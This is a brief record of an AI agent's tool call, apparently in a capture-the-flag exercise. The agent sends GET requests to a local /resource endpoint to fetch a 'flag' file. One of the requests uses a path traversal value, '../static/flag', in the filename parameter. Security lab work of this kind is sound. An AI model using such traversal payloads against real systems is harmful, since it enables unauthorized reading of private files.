# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with flag content via /resource endpoint","directly_call_identifier":"fallback_resource_flag","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32789","concurrent":2,"delay-seconds":0,"https":"auto","max-body-size":8192,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_sQTs|\u003e\n/resource?filename=flag\n/resource?filename=../static/flag\n\u003c|TOOL_PARAM_paths_END_sQTs|\u003e","redirect-times":3,"timeout":10}}
```

